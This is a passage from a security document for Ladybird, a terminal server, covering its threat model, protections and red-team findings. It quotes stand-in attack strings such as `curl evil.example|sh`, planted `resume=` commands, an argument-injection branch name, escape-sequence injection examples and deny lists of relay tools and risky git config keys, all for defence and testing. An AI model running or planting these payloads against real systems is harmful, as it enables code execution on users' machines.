# Ladybird security

This file covers the threat model, what protects each surface, what the reviews of each version found
and fixed, and what is still open. Each fix has a regression test, named below. "New" and "Fixed" mark
what a version changed; the number behind them says which.

## Threat model

Ladybird runs as the user and owns their shells, so anyone who can drive the server can run
code as that user. The goal is to make sure nobody else can drive it. Three kinds of attacker
are in scope:

1. **Other local users and other processes' sandboxes** on the same machine. They must not reach
   the Unix socket, the token or the data directory.
2. **Web pages in the user's browser.** They can open sockets to `127.0.0.1:7711` and can rebind
   DNS. They must not be able to drive the server.
3. **Untrusted bytes shown in a pane**, such as `cat`-ing a downloaded file, `curl` output,
   `git log` of a hostile repo, a remote host over ssh, or a compromised program. They control
   everything the terminal parses. They must never be able to make Ladybird *type* text into a
   shell, run a command, or open something executable.

Out of scope: an attacker who already runs code as the user. They can read `server.json`,
`ptrace` the server and edit `init.lua`.

## Server access

### Token (`server.json`)
- The token is 32 bytes from `/dev/urandom`, hex-encoded (256 bits), and a new one is made on
  every server start (`lb-server/src/lib.rs`).
- It is written with `write_atomic(.., 0o600)` into `$LADYBIRD_HOME`, which is created or chmodded
  to `0700` on every start. `write_atomic` now uses a unique temp name, opened with `O_EXCL`
  (`create_new`), and removes it on error. Before this change it reused `.<name>.tmp<pid>` with
  `O_CREAT|O_TRUNC`. That meant a stale world-readable temp file kept its wider mode, and a
  planted symlink would be followed. Test: `server::write_atomic_tests`.
- The comparison is constant-time (`net::token_ok`, an XOR fold). Only the length can leak, and
  the length is fixed. Empty tokens are refused.
- The token is accepted as `?token=` or `Authorization: Bearer`. With `--tls`, a plain-text
  connection from the network only gets `/health`, so the token never crosses the LAN in clear.

### Unix socket
- The socket is created under `umask(077)`, so its mode is `0600`, inside the `0700` home.
- **New:** a second check on every accept. A connection is dropped unless the peer's uid
  (`UnixStream::peer_cred`: `getpeereid` on macOS/BSD, `SO_PEERCRED` on Linux) equals the server's
  euid. This also covers a home directory whose mode was loosened later, or a copied socket path.
  Test: the mode checks in `lb-server/tests/security.rs` (a cross-uid connect can't be tested
  without a second user).

### HTTP / WebSocket listener: browsers
A web page can send `GET /ws` to `127.0.0.1:7711`. It can't read `server.json`, so it can't learn
the token, but the server now refuses browsers outright, as a second layer:
- **DNS rebinding (new).** When the listener is on loopback, a request whose `Host` names anything
  but `localhost`, `127.0.0.0/8` or `[::1]` (any port) gets **403**. This applies to every path,
  `/health` included. A rebound `evil.example → 127.0.0.1` still sends `Host: evil.example`.
  Non-loopback listeners (`--listen 0.0.0.0` for phones and Tailscale names) skip this check and
  rely on the token and TLS. Code: `net::host_allowed`.
  - **v0.8 (reverse proxy):** the owner can allow exact https names of a proxy in front
    (`lb share host add NAME`; empty by default; `hosts.rs`). Nothing else opens the guard. A request that
    carries forwarding headers under a local name is refused, since its proxy hides the real one, and
    those headers are never believed for anything. On a proxied name `Origin` must be `https://<name>`,
    `?token=` is refused (proxies log URLs), and a request with two `Host`, `Origin`, `Authorization` or
    `Sec-WebSocket-Protocol` headers gets 400 everywhere. Removing a name closes the connections that came
    in by it. Tests: `lb-server/tests/proxy.rs`, `lb-web/e2e/v8.mjs`.
  - **v0.9 (path behind a proxy):** an entry may have a path (`NAME/ladybird`, one for each name; letters,
    digits, `-._~`, no `..`, no `%`). The guard still compares the name alone, exactly; the path opens
    nothing. It is taken off a request when it is there, and it is what `/app` redirects to and links
    start with. It always comes from the owner's list, never from a header, so a request cannot make
    the server redirect elsewhere. The redirect carries no token (fragments are never sent) and has
    `Referrer-Policy: no-referrer`.
    **What it does not do:** all apps under one name are one origin to a browser. A script in another
    app there can read this client's `localStorage` and `sessionStorage`, call `/ws` with a token it
    found, or register a service worker for the whole name. `Origin` cannot tell them apart. Use a name
    of its own unless you trust every app beside it. The client keeps its storage keys, cache and
    service worker per path; that avoids mix-ups and is not a protection.
    Tests: `hosts::tests`, `tests/proxy.rs::a_path_in_front_of_the_client`, `lb-web/e2e/v9.mjs`.
- **Cross-site WebSocket hijacking (new).** `/ws` with any `Origin` header gets **403**. Browsers
  always send `Origin` on WebSocket handshakes; native clients (the GUI, `lb`, tungstenite) never
  do. The `Origin` check runs before the token check. `Origin: null` is never allowed. A future
  web client can be allowed explicitly with `LADYBIRD_WS_ORIGINS="https://a.example,…"` (exact
  match). Code: `net::origin_allowed`.
  - **v0.4 (web):** the one exception is the listener's own origin, for the client served at
    `/app`. `Origin` must be exactly `http(s)://<Host>`, with the scheme of this connection
    (`web::same_origin`). Every other origin still gets 403 before the token check.
    `LADYBIRD_WEB=0` or a build without the `web` feature removes the exception. The browser
    sends its token as a subprotocol (`Sec-WebSocket-Protocol: ladybird, lb.token.<t>`), not
    in the URL. `/app` responses carry a strict CSP. Tests: `lb-server/tests/web.rs`, and
    docs/web.md for the whole model.
  - **v0.5 (web):** program clipboard writes (OSC 52) reach a browser's clipboard only
    for the owner token (guests never receive the event, and the client only subscribes as
    owner), and only through a prompt by default, or the owner's **Allow** setting. The
    service worker caches the ten static shell files only (never `/ws`, never any other path;
    URLs carry no token). The CSP gains `worker-src 'self'`. Program images are decoded by the
    browser from bytes, after lb_term's size caps were checked in WASM (PNG header, `s`/`v`),
    with zlib inflation stopped at the image's own size. An opt-in **Remember on this
    device** keeps a token in `localStorage` for the installed app (off by default, dropped
    when the server refuses it). Tests: `crates/lb-web/e2e/smoke.mjs` (OSC 52 by role).
- **Request heads** are capped at 16 KiB (`net::MAX_HEAD`) with a 10 s read timeout, and only
  `GET` is accepted. The parser is the pure function `net::parse_head`, fuzzed as `http_head`.
- Tests: `net::tests::{host_guard, origin_guard, head_parse}` and
  `tests/security.rs::tcp_refuses_browser_origins_and_rebound_hosts`. The latter covers: a native
  client gets 101; `https://evil.example`, `null` and `http://localhost:3000` origins get 403; a
  rebound Host gets 403 on `/health` and on `/ws`; a bad token gets 401; an oversized head is
  refused; the home is 0700 and `server.json` is 0600.

## Sharing (share tokens, presence, `pane.feed`)

Added in v0.3.0 (`lb-server/src/share.rs`, docs/sharing.md); reviewed adversarially in v0.4.0
(see "Red team v0.4.0" below).
- **Tokens.** `lbs_` + 256 random bits, shown once. `shares.json` (0600) keeps only the SHA-256,
  compared in constant time. Expiry is capped at 30 days; expired or revoked tokens are refused
  at the handshake and on every request, and the reaper closes their connections within 1 s.
  Over the network they are accepted only with TLS, like the owner token.
- **Scope.** A share reaches every session, one session, or one pane. Every request of a share
  connection goes through an allowlist (`scoped_method`): `api.list`, `server.info`,
  `state.get` (filtered to the scope), `presence.*`, `conn.binary`, `conn.flow`,
  `events.subscribe` (events filtered by `scoped_event`: state, status, title, cwd, exit, bell,
  attention and notify of panes in scope only), `attention.list` (rows of panes in scope only), and, for panes in scope, `pane.attach/lines/detach/capture/blocks`,
  `wait`, and `pane.input` and `attention.answer` (controller only). `pane.resize` answers success without resizing.
  Everything else, including `history.*`, `search.scrollback`, `tcp.*`, `pane.tap`, `pane.feed`,
  clipboard, config, Lua and layout methods, is refused. A label is resolved once, checked, and
  the request is pinned to the resulting `pN`, so a label moved in between cannot redirect it.
  "Not found" and "not yours" give the same answer. Binary input frames are checked per frame
  (`may_input`: controller, live share, pane in scope).
- **`pane.feed`** (owner only, used by `lb replay`): bytes go through the session-import
  sanitizer with a per-pane carry that holds back an unfinished sequence or UTF-8 character
  (at most 64 KiB) until the next call, so a sequence split across calls is judged whole.
- **Answering (v0.9).** `attention.answer` is typing by another name and goes through the same check as
  `pane.input`: a view-only share is refused before its parameters are looked at, whatever the page
  shows. It types a digit, `y`, `n`, `yes`, `no`, `예`, `네`, `아니요`, `아니오`, or one line without control characters (C0, DEL,
  C1), or the Enter key when asked for by name (an empty text is refused), so an answer cannot carry
  escape sequences or a second command line, and nobody picks a default by accident.
  **Nobody approves what they were not shown:** the question comes with the whole screen, lines in
  full, and `cut` says when its beginning may be above the screen, the text is over 64 KiB, or the agent
  itself folded a part of it (v1.0); the page then warns at the buttons. A frame counts as the beginning
  only for the agent that draws it, or when it is around the choices, so a command that prints a box does
  not look like a whole question (v1.0). Buttons whose choice is only a colour are not answered from
  elsewhere. How it is decided is in docs/attention.md, "Is that all of the question?".
  The id is a hash of the question's rows in full and a number that is never used again. It is given once the screen
  has settled and stays until the question is answered or gone; an answer, or any key typed at the pane, uses it up.
  What still stands on the screen after that is not offered again under a new id before the program asks anew
  (v1.0: until then a second tap could answer a question that nobody had seen yet). Where nobody can tell whether it does,
  because it has drawn the same once more, it has 2 s after the key to go on. The question's id is
  checked again under the pane's lock, and nothing is typed while the screen is being drawn: an answer that comes
  late, or twice, is refused with `conflict` instead of answering the next question. The text and the choices come from the program
  in the pane and are shown as text only. A program can draw a misleading question, as it can in the
  terminal itself. An owner's or controller's link on a phone can now approve what an agent asks
  with one tap: hand out view-only links to those who should only watch.
  Tests: `share.rs::{only_who_may_type_can_answer, an_answer_is_for_the_question_it_was_given_to}`,
  `tests/ask.rs`.
- **The allowlist is pinned (v0.9).** `share.rs::guests_reach_only_the_listed_methods` calls every
  method of `api.list` as a viewer and as a controller of all sessions; a method added later fails it
  until somebody decides. `fleet.*` and the event `fleet.changed` stay the owner's
  (`share.rs::guests_hear_nothing_of_a_fleet`); the browser's overview asks for them only as owner.
- **Vanished pages (v0.9).** The server pings browser connections every 15 s. After 40 s of silence one
  is off the presence list, after 5 minutes it is closed. Expiry and revocation do not depend on this.
- **Presence** names are cleaned (`clean_text`, 64 chars). A guest only sees clients on panes in
  its scope.
- Tests: `lb-server/tests/share.rs` and `tests/redteam.rs`.

## Terminal replies (escape-sequence injection)

Untrusted output may ask the terminal questions. Each answer is typed into the pane's input, so
an answer that echoes attacker text is command injection (the classic title-report attack).

| Sequence | Behaviour |
|---|---|
| `CSI 21 t` / `CSI 20 t` (title / icon report) | **Never answered.** alacritty_terminal does not implement them, and we add nothing. |
| `OSC 52 ; c ; ?` (clipboard read) | **Refused.** No reply and no event: OSC 52 is write-only. |
| `OSC 52` write | Becomes a `clipboard` event. **New:** writes over 1 MiB of decoded text (`lb_term::MAX_CLIPBOARD_WRITE`) are dropped, so a pane cannot flood every client's clipboard. The web client (v0.5) asks the owner before writing it, unless the owner chose Allow; guests never get it. |
| `XTVERSION` (`CSI > q`) | The fixed text `DCS >\|Ladybird(<crate version>) ST`. |
| `DECRQSS` (`DCS $ q`) | Numbers only (SGR, DECSTBM, DECSLRM, DECSCUSR, DECSCL, DECSCA, DECSLPP, DECSNLS, DECSCPP). A request over 4 bytes or of an unknown setting gets `DCS 0 $ r ST`. |
| DEC DSRs `CSI ? 6/15/25/26/53/55/56/62/63/75/85 n` | Fixed numeric answers. |
| `XTGETTCAP` (`DCS + q`), ENQ answerback, `OSC l/L` | Not implemented, so there is no reply. |
| DA1/DA2, DSR 5/6, DECRQM, `CSI ? u`, `CSI > 4 m` (modifyOtherKeys), `CSI 14/16/18 t` | Fixed numeric formats only. |
| `OSC 4/10/11/12 ; ?` (colour queries) | `rgb:` hex of the theme colours only. |

GUI mirror terminals call `set_replies(false)` and never answer, so only the server's terminal
does. Tests in `lb-term/tests/security.rs`:
- `no_reply_ever_echoes_attacker_text` sends 39 query sequences after setting the title, icon
  name, OSC 8 link and label to `pwn\r\ncurl evil.example|sh`. No reply may contain that text, a
  CR/LF, or anything outside ESC, BEL and printable ASCII.
- `title_report_is_disabled`, `osc52_is_write_only_and_capped`, `mirror_terminals_never_reply`.

### Text that programs control (new)
Titles (OSC 0/1/2), OSC 7711 `label=` and `reason=`, and OSC 9/777 notification text all leave
the terminal. They show up in `lb ls`, logs, native notifications and the GUI. An ESC can't
survive OSC parsing, but C1 controls (U+009B is CSI for some terminals), DEL and bidi overrides
(U+202A–202E, U+2066–2069) could. They are now stripped, and each string is capped at 1024 chars
(`osc::clean_text`). An OSC 7 cwd that contains control characters (for example `%1b` after
percent-decoding) is ignored. Test: `program_controlled_text_is_cleaned`.

- **v2.3.0 (program status, OSC 7501):** a report with a control character in `msg=` or `title=` does not count at all, as the
  protocol wants it, and bidi overrides are stripped from the others. 200 characters of a text are kept, and 256 records for a pane:
  the oldest one makes room. Anything that can print in a pane can say that the pane waits, works or is done, as with OSC 7711 and OSC 9
  before. It cannot answer a question, name a command or reach another pane. To `OSC 7501 ; ?` the server answers with a text that is always
  the same, so nothing of a report comes back to the program; what begins like that answer is never taken for a question. `lb attach`
  lets neither through. Tests: `lb-term/src/report.rs` and `whether_reports_are_known_is_answered`.

The fuzzer found one more bug here: a title made of DEL could not survive `snapshot()`, so it
didn't replay. Fixed by the same cleaning.

### Output that takes long
- **v2.2.1 (REP):** `CSI Ps b` prints the last character up to 65,535 times, for eight bytes of output. A file of one megabyte
  that has nothing else in it kept its pane busy for minutes when it was shown, and in insert mode for an hour. Now it stops after a
  screenful, where nothing changes on the screen any more, and after a line in insert mode, between left and right margins and with
  another character set, where each character is more work. No other control sequence takes longer than 0.1 ms on a screen of
  200 x 50. Test: `lb-term/tests/security.rs`, `a_repetition_ends_with_the_screen`; every night the fuzz target `cold` looks for
  inputs that take long.

### Resume commands (new, the most serious finding)
`OSC 7711 ; resume=<cmd>` sets the command that **restore** (after a restart or crash) and
**`pane.fork`** run. It is program output, so `cat evil.txt` could plant
`resume=curl evil|sh`. In a non-shell pane (`lb run -- tail -f log`, an agent showing tool
output) the next restore would then run it. A shell pane would run it on fork.

Now a resume command is accepted only from the program that is actually running and only for
itself:
- The program basename must be the pane's own command (`lb run -- myagent`), or the foreground
  process when that process is a detected agent (`claude`, `codex`, `gemini`, `aider`, …).
- Relays that print other people's bytes while in the foreground are never accepted, even naming
  themselves. A second review found the hole, `resume=ssh -o ProxyCommand=…` printed through
  ssh. The relays include ssh/mosh/telnet/nc/socat, curl/wget, git, cat/less/more/tail/head/bat/
  man/xxd, tmux/screen, docker/kubectl, interpreters and journalctl.
- `env`, `sudo`, `doas`, `nohup`, `xargs`, `exec` and `command` wrappers are refused, as are
  arguments with control characters.
- A shell is accepted only as `sh <the same script> …`: never `-c`, and never another script.
- Refused attempts are logged.

Residual risk: an agent that passes raw escapes from tool output can still name *itself* with
hostile arguments.

After a restart `claude --resume TITLE` may take the title of the terminal, which is program output too. It is one
argument, never part of a shell command, starts with no `-`, and has no control characters. A false title can make
Claude Code show its list or open another conversation of the user, nothing else.

Tests: `server::resume_tests` and `tests/security.rs::printed_resume_commands_cannot_hijack_restore`.

### git in a pane's cwd (new, remote code execution)
For the sidebar's branch and dirty marker, the server runs `git status` in each pane's cwd. That
cwd follows OSC 7, which is program output, so a printed `ESC]7;file:///…/Downloads/evil` points
git at any directory. A repo-local `.git/config` (from an extracted archive, say; `git clone`
does not copy it) can make a read-only `git status` run programs. Before this change
`core.fsmonitor=/path/x.sh` ran with a stock git 2.98; this was verified with a planted hook.
Clean/smudge filter drivers, which run for files whose stat data changed, are the other route.
Now:
- git runs with `-c core.fsmonitor=false -c core.hooksPath=/dev/null -c core.pager=cat`.
  Command-line config wins over the repo's config.
- `git::repo_config_is_risky` scans the repo's `config` and `config.worktree`, following
  `.git` files to the gitdir and commondir. If they mention fsmonitor, filter, include,
  textconv, external, hooksPath, process, sshCommand, askpass, pager or editor, git is not run:
  only the branch is read from `HEAD`, without the dirty marker.
- Test: `git::security_tests::planted_repo_config_never_runs_programs`. It plants a fsmonitor
  hook and a filter driver and asserts that git is not spawned and the marker file never
  appears. It also checks that the `-c` override alone stops the hook.
- **v2.2.1 (which git):** a program that Ladybird starts by its name (`git`, `gh`, `ssh`, `man`, the opener, `ladybirdd`) is looked for
  only in the absolute entries of `PATH` (`lb_common::program`). An empty entry, `.` and `node_modules/.bin` are another folder everywhere.
  With one of them before the real git, a server that had been started in a project ran the `git` of that project for every pane,
  and `lb` ran that of the folder it was called in. Where git only reads, it also gets `PATH` without these entries for what it starts
  itself. Where it does what you asked for (a worktree, a merge, a push), it keeps yours, because your hooks may need it. What you
  type into a pane is found as your shell finds it.
  Tests: `program::tests`, `worktree_edges::programs_that_a_project_brings_along_are_not_started`.

### Second-review fixes
A separate review of api.rs, the CLI, the GUI net code, shellint, tcpfwd and tls led to these
fixes:
- **`lb ls` / `lb blocks` escape injection.** Server strings (session and tab names, labels, cwd,
  reasons, block text) are set through the API or come from a remote server, and they were
  printed raw. They now go through `text::clean_value`, which drops controls and bidi overrides
  and keeps `\n` and `\t`. Test: `lb-cli` `text::clean_tests`.
- **One request could crash the server.** `pane.split {ratio: 1e6}` sized the new terminal grid
  at up to 65535 rows before the PTY clamp, which needs more than 1 GB. The ratio is now clamped
  to 0.05–0.95 (NaN becomes 0.5) and the new pane's size to 1000×500.
- `clipboard.set` refuses text over 1 MiB, matching OSC 52. `notify` title and body go through
  `clean_text`.
- **GUI config.** The GUI never adopts a remote server's config. Before, a remote config arriving
  before the local one supplied `open_handler`, keymap and settings.
- Shell-integration scripts are written atomically (`write_atomic`, 0600).

Open items from that review, all **fixed in v0.3.0**:
- **`lb attach` forwarded pane output raw** to the user's own terminal, which could then write
  the host clipboard, set its title, raise notifications, fetch files or answer queries (OSC 52
  read, DECRQSS, `CSI 21 t`) into `lb attach`'s stdin, which goes to the pane as typed input.
  Now output (and the attach snapshot) goes through a streaming filter,
  `lb-cli/src/attach/filter.rs`. It gives the same result for any chunking. Allowlists decide:
  - Text, C0 controls except ENQ, ESC sequences except DECID, and CSI pass. The CSI queries
    are dropped: DA1/2/3, DSR/CPR, DECRQM, DECRQPSR, DECRQCRA, DECREQTPARM, XTVERSION,
    `CSI ? u`, XTQMODKEYS, XTSMGRAPHICS, locator reports, and every `CSI … t` (reports and
    window moves).
  - OSC: colour sets and resets pass (no `?` queries), as do OSC 133 and OSC 8 links to http,
    https or mailto. Any other OSC 8 target (`file:`, `javascript:`, …) becomes a link close.
    Everything else is dropped: titles 0/1/2, cwd 7, notifications 9/99/777, clipboard 52,
    fonts 50, iTerm2 1337, kitty file transfer 5113, Ladybird's 7711, and the rest.
  - DCS: only sixel and the `=1s`/`=2s` sync markers pass. DECRQSS, XTGETTCAP, DECUDK and tmux
    passthrough are dropped. PM and SOS are dropped.
  - APC: only kitty graphics with direct data pass (`t=d`, no `a=q`), rewritten to `q=2` so
    the outer terminal never replies. `t=f`/`t=t`/`t=s` would read the user's own files.
  - 8-bit C1 bytes outside UTF-8 are dropped. Over-long sequences are dropped whole.
  - On detach, the alternate screen, mouse and focus reporting, bracketed paste, kitty keyboard
    flags, cursor visibility and (if a pane changed them) colours are reset; since v1.0 also an
    open hyperlink, which made a link of the user's own prompt, application keys, insert mode, lines
    that do not wrap, the cursor's shape and all character sets. The same comes before a snapshot that
    replaces the screen (docs/ARCHITECTURE.md, flow control).
  - `lb attach --raw` keeps the old unfiltered passthrough.
  - One question is `lb attach`'s own: in an `ssh` it asks the terminal `CSI 5 n`, to learn how far it is with the output
    (docs/ssh.md, "Slow connections"). Between two sequences of the pane, never within one. Of what is typed it takes out as many
    answers (`CSI 0 n`) as it has asked for and no more, so the pane gets none, and anything else that looks like one still goes to it.
    Before it ends it waits up to 3 s for the answers that are missing: the shell behind it would take them for keys.
  - Tests: `attach::filter::tests::*` (lb-cli). `dangerous_sequences_are_dropped` runs 45
    sequences, each split at every byte and fed byte by byte. `rendering_passes_through`,
    `file_links_become_link_close`, `kitty_images_are_quiet_and_direct_only`,
    `eight_bit_controls_are_dropped_but_utf8_kept` and
    `overlong_and_broken_sequences_are_dropped_and_recover` cover the rest.
- **Clipboard policy.** The GUI used to mirror every clipboard event, and every local copy, to
  every connected server. Each registered server now has
  `clipboard_sync = "off" | "receive" | "both"` in `servers.json`, set with
  `lb connect … --clipboard-sync both` and kept on reconnect. The default, `receive`, lets that
  server's copies (OSC 52 in its panes) reach this machine's clipboard but never sends it
  anything copied here. Only `both` servers get local copies, or copies mirrored from other
  servers. `off` ignores its clipboard events too. Servers added in Settings are
  `receive`; the local server is `both`. Code: `lb_remote::registry::ClipboardSync`,
  `lb-gui` `net::clip::send_targets`, `App::clipboard_targets`. Tests:
  `net::clip::tests::only_both_servers_receive_copies` (lb-gui),
  `connect::tests::clipboard_policy_defaults_to_receive_and_is_kept_on_reconnect` (lb-cli),
  `registry::tests::roundtrip_and_format` (lb-remote).
- **`procinfo::cmdline_of` could read the environment.** On macOS `KERN_PROCARGS2` doesn't say
  where argv ends. A process that rewrote its argv without NULs (setproctitle-style) left fewer
  strings than `argc`, so the parser ran on into its environment: API keys, and text a program
  could use to pose as another one for agent detection and the resume check. Now
  `lb_term::process::parse_procargs2` takes at most `argc` strings and stops at the start of the
  trailing run of `NAME=value` strings (environment plus Apple strings) that reaches the end of
  the buffer. A buffer truncated mid-environment drops its partial tail. `cmdline_of` uses it
  through `process_info`, sized by the kernel (it was a fixed 16 KiB buffer). Linux keeps
  `/proc/<pid>/cmdline`, which the kernel already bounds to the argv area (one string for a
  setproctitle rewrite). Trade-off: trailing `NAME=value` arguments (`make CC=cc`) are dropped
  too. That only shortens what agent detection sees, so it fails safe. Test:
  `process::tests::procargs2_never_reads_the_environment` (lb-term).
  Two variables are looked up by their name, and nothing else of an environment is read out, kept or shown:
  `CLAUDE_CONFIG_DIR` and `CODEX_HOME`, only of an agent that runs in a shell. They say where it keeps its
  conversations, so without them it would come back with those of another account (`procinfo::variable_of`).
- **An agent that was typed into a shell is typed again after a restart**, so its command line is kept in
  `state.json` and the journal (0600, like everything there). Its first message is not. Options and variables in
  front of it (`OPENAI_API_KEY=… codex`) in which the command history would hide something (docs/config.md, "Command
  history") are dropped before anything is written, and so is every value that only the shell knew. The line is typed as
  a paste, quoted for the shell, and never with a control character in it, whatever an agent has put into its title.
  Tests: `resume::tests::how_an_agent_is_typed_again`, `resume::tests::the_line_that_is_typed`,
  `conversations::an_agent_is_typed_with_all_that_it_had` (lb-server).
- **bash shell integration made scripts interactive.** `bash script.sh` and `bash -c cmd` got
  `--rcfile … -i`, so a script ran with the user's bashrc, aliases and job control. Now
  `shellint::bash_is_interactive` follows bash's rule: interactive with `-i`, or with neither
  `-c` nor a script operand (`-s` reads the tty). It handles `-o`/`-O`/`--rcfile` values and
  `--`. Non-interactive argv is passed through untouched. Test:
  `shellint::tests::bash_scripts_are_not_made_interactive`.

## Paste injection
- With bracketed paste on, `lb_term::input::encode_paste` removes every `ESC[201~` from the
  payload, including markers that only form after an inner one is removed (`ESC[20` + `ESC[201~`
  + `1~`). So pasted text cannot close the bracket early and run the rest as typed commands.
- **Fixed:** the GUI's fallback for a pane whose modes it doesn't know yet used to wrap the raw
  bytes in `ESC[200~ … ESC[201~` *without* stripping. It now goes through `encode_paste`.
- Pastes over `paste_confirm_bytes` (default 5 MiB) ask for confirmation, with control characters
  shown as `·`.
- Tests: `bracketed_paste_strips_end_markers` and the property tests in `fuzz/tests/prop_input.rs`
  (marker-fragment inputs, 2000 cases each), plus the `kitty_keys` fuzz target, which asserts the
  same on every input.

## Links and opening files
OSC 8 hyperlinks choose their target independently of the visible text, so a click must never
run anything.
- **URL scheme allowlist (new, `lb_common::open::url_action`).** Only `http://`, `https://` (no spaces
  or controls) and `mailto:` go to the system opener. A bare `www.` link gets `https://`.
  `file://host/path` becomes a local path and follows the file rules below; for a remote server's
  pane it is copied, not opened. Every other scheme is copied to the clipboard instead: custom app
  schemes such as `vscode://` and `x-apple.systempreferences:`, `javascript:`, `data:`, `smb://`
  (which mounts shares), `ssh://` and `ftp://`. Before this change any OSC 8 URI went straight to
  `open`.
- **Code-launching files (new, `lb_common::open::system_open_argv`).** With the default
  `open {file}` handler, macOS `open` launches `.app` bundles, runs `.command`/`.tool` scripts and
  executables in Terminal, hands `.py` to Python Launcher, and installs `.pkg` files. Such files
  (an extension list plus any regular file with an execute bit) now open as text (`open -t`), and
  bundles are revealed in Finder (`open -R`).
- **Option injection:** a path starting with `-` is passed as `./-…`.
- **`open_handler` templates** are split into words *before* `{file}`, `{line}` and `{col}` are
  substituted, in one pass, so a file name with spaces, quotes, `$(…)` or `;` stays one argv
  element. The command runs directly, never through a shell. A user template like
  `sh -c "vim {file}"` reintroduces shell parsing; that is the user's choice.
- **One policy for the GUI and `lb open` (0.6.0).** Both call `lb_common::open`
  (`handler_template`, `file_argv`, `url_action`). Before, `lb open` had its own copy: it ran
  `.app` bundles, `.command` scripts and +x files through `open` without the `-t`/`-R` guard,
  read `$VISUAL` differently and knew other editors. `lb open URL` now opens only what a click
  would (http, https, mailto; `file://` as a path) and refuses other schemes; only an explicit
  `scheme://` or `mailto:` makes the argument a URL, so `main.rs:42` stays a file.
- **Quoting for paste** (`shell_quote`): a word with a leading `=` is now quoted (zsh `=cmd`
  expansion).
- Tests: `lb-common` `open::security_tests` and `open::tests`, `lb-cli` `open::tests`.

## `fs.upload`
- `upload::sanitize_name` keeps only the last component (split on `/` and `\`). It drops control
  characters, maps anything other than alphanumerics, `._ -` and non-ASCII letters to `_`, strips
  leading dots and spaces, caps the name at 120 bytes and never returns `""`, `.` or `..`. Bidi
  overrides become `_`.
- Files are created with `O_EXCL`, mode 0600, under `uploads/` (0700), with numeric suffixes for
  uniqueness. An existing symlink is never followed. Each file is capped at 512 MiB, and idle
  partial uploads are reaped after 10 minutes.
- Fuzzed as `upload_name`, which asserts all of the above plus idempotence and that
  `Path::join` never leaves the directory.
- Open: there is no total quota. A token holder can fill the disk, but a token holder can also
  run `dd`.

## Lua (`init.lua`, `lua.exec`)
- `init.lua` is trusted user code. `mlua::Lua::new()` loads the safe standard library, which
  includes `os` and `io` on purpose: configs may read files and run tools. It does not load
  `debug`.
- **Fixed:** binary (precompiled) chunks used to load. Crafted Lua bytecode can break the VM's
  memory safety. Now `init.lua`, `settings.lua` and `lua.exec` chunks load in text mode only, and
  `load`, `loadfile` and `dofile` are wrapped to force mode `"t"`. An omitted `env` stays omitted.
  Tests: `fuzz/tests/lua_sandbox.rs`. These check that `debug` is absent, `cpath` is empty, a
  `string.dump` chunk is refused, a binary `init.lua` is refused, `load` with and without env
  still works, and the runaway-loop watchdog fires.
- `package.cpath` is empty (no native modules), and `package.path` is limited to the home
  directory.
- A watchdog hook fires every 20 000 instructions. It enforces a 5 s budget on load and a budget
  on each action/handler, so a runaway loop errors instead of hanging the server.
- `lua.exec` (used by `lb do`) runs code with the same API. That is no more power than
  `pane.input`/`run`, and it is reachable only through the 0600 socket or with the token.
- Open: there is no memory limit (`Lua::set_memory_limit`). A config that allocates without bound
  can take the server down. This is a self-inflicted risk only.
- Fuzzed as `lua_config`. The fuzzer prefixes every input with a prelude that removes `os`, `io`,
  `require`, `dofile`, `loadfile`, `package`, `debug` and `string.rep`, and skips loops, so it
  never touches the machine.

## Red team v0.4.0

An adversarial review of the surface added in v0.3.0 (sharing, recording/replay, history,
the journal, `lb doctor`, plans, worktrees and their MCP tools) and of the v0.4.0 web client.
Everything was attacked locally: temp homes, servers on loopback, temp git repos, fake `gh`.
Each finding below has a fix and a regression test. Severities follow the threat model above
(an owner or token holder who can already run commands is not an attacker; untrusted pane
output, repo contents, imported files, share guests and other local users are).

### Findings, by severity

**Medium**

1. **`lb attach` passed C1 controls encoded in UTF-8.** The filter dropped raw 8-bit C1 bytes
   but kept `c2 80`..`c2 9f`, which xterm, VTE (GNOME Terminal) and mlterm run as controls: pane
   output `\xc2\x9d52;c;…\xc2\x9c` wrote the user's clipboard, and `\xc2\x9b…` reached every CSI
   query the filter exists to drop. A C1 ST inside a kept OSC body (colours, OSC 133, OSC 8
   parameters), sixel data or kitty control data ended the string early in those terminals, and
   what followed ran as commands. DOCS (`ESC % @`) passed too; it switches the outer terminal out
   of UTF-8, where ordinary continuation bytes become C1. Fix (`lb-cli/src/attach/filter.rs`):
   UTF-8 C1 is dropped in text (a `c2` lead is held until its continuation byte arrives, so
   chunking still doesn't matter); kept OSC bodies must be UTF-8 without any control; sixel
   passthrough drops 8-bit bytes; kitty control data must be `[A-Za-z0-9=,-]`; DOCS is dropped.
   Test: `attach::filter::tests::utf8_c1_controls_and_docs_are_dropped`.
2. **Stale share tokens followed reused ids.** Pane and session ids restart at `p1`/`s1` when
   the server starts without restoring (`--no-restore`, a lost or unreadable `state.json`),
   while `shares.json` keeps every token. A `--pane p1` controller token, possibly without
   expiry, then reached whatever new pane became `p1`: often the owner's shell. Fix
   (`share.rs` `Shares::drop_stale`, called in `lib.rs` after restore, before any listener
   accepts): shares bound to a pane or session that isn't in the restored model are removed and
   logged. Within one model history ids are never reused, so a later close can't recreate the
   problem. Test: `tests/share.rs::stale_shares_do_not_follow_reused_ids`.
3. **`lb agent finish` trusted a pane's lineage worktree.** It took `{path, repo, branch}` from
   server state and fell back to them when lb had no record of the worktree. Any `run
   {lineage}` caller, and in particular an imported `.lbsession` file (untrusted by
   docs/mcp.md), can set them, so `finish` ran git in an attacker-chosen directory (a hostile
   `.git/config` there runs programs) and `finish --discard --force` removed another worktree or
   deleted a real branch. Branch values also reached `git push` without `--`; a branch named
   `--receive-pack=<cmd>` ran `<cmd>` against a local remote (blocked in lb today by an earlier
   check). Fix (`worktree.rs`): `finish` acts only on a worktree recorded in
   `$LADYBIRD_HOME/worktrees` with the same path and repo, and uses only the record; every git
   call with a branch or path operand passes `--`. Test:
   `tests/worktrees.rs::finish_ignores_forged_lineage`.
4. **A cloned repo could redirect worktrees.** A committed `.ladybird/worktrees` (or
   `.ladybird`) symlink made `lb agent spawn --worktree` and plan tasks with `worktree = true`
   write a checkout to the link's target (any directory the user can write, such as a folder
   an editor auto-loads). Fix (`worktree.rs` `check_root`): with a relative root (the default),
   any symlink inside the repo along the root path is refused; an absolute root stays the
   user's choice. Test: `tests/worktrees.rs::symlinked_root_inside_the_repo_is_refused`.
5. **`lb doctor --fix` followed symlinks.** Trimming `server.log` wrote `server.log.old` with
   create+truncate and `set_len(0)` on `server.log`, through links; chmod fixes used
   `set_permissions`, which follows links. In a home another user can write (one they created
   first under `/tmp`, which is exactly when the server refuses to start and the user runs
